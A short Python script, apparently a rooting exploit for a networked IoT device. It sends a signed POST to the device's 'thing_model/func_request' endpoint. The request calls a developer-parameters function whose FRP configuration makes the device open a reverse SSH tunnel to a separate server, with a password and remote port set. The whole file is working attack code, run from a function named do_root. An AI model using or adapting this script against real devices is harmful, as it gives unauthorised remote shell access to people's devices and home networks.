#!/usr/bin/env python3

import hashlib
import json
import time
import urllib.error
import urllib.request
import uuid

IP = "192.168.1.99"
PORT = 12345
DEVICE_ID = "B0E9FEAABBCC"
TOKEN = "aaaaaaaa-bbbb-cccc-dddd-eeeeeeeeeeee"

FRP_CONFIG={
    "server_ip": "192.168.1.33",
    "server_port": 9999,
    "passwd": "hunter2",
    "remote_port": 9998,
    "enable_time": 3600,
}

PARAMS = {
    "cc":{
        "ssh": FRP_CONFIG,
        "is_save_db3": False,
        "is_upload_debug": False,
    }
}

SET_DEVELOPER_PARAMS = 0x41b

def md5(data):
    return hashlib.md5(data.encode('utf-8')).hexdigest()

def do_request(url, data, auth):
    headers = {'Auth': auth, 'Accept': 'application/json', 'Content-Type': 'application/json'}
    req = urllib.request.Request(url, headers=headers, data=data, method="POST")
    with urllib.request.urlopen(req) as response:
        print(response.read())

def set_developer_params_req(device_id, token, params):
    body = {
        'version': '1',
        'code': 3,
        'deviceID': device_id,
        'payload': {
            'functionID': SET_DEVELOPER_PARAMS,
            'requestID': str(uuid.uuid4()),
            'timestamp': int(time.time() * 1000),
            'params': {'0': PARAMS}
        },
    }
    body = json.dumps(body, separators=(',', ':'), ensure_ascii=False)
    return body.encode('utf-8'), md5(body + token)

def do_root():
    body, auth = set_developer_params_req(DEVICE_ID, TOKEN, PARAMS)
    do_request(f"http://{IP}:{PORT}/thing_model/func_request", body, auth)

if __name__=="__main__":
    do_root()
    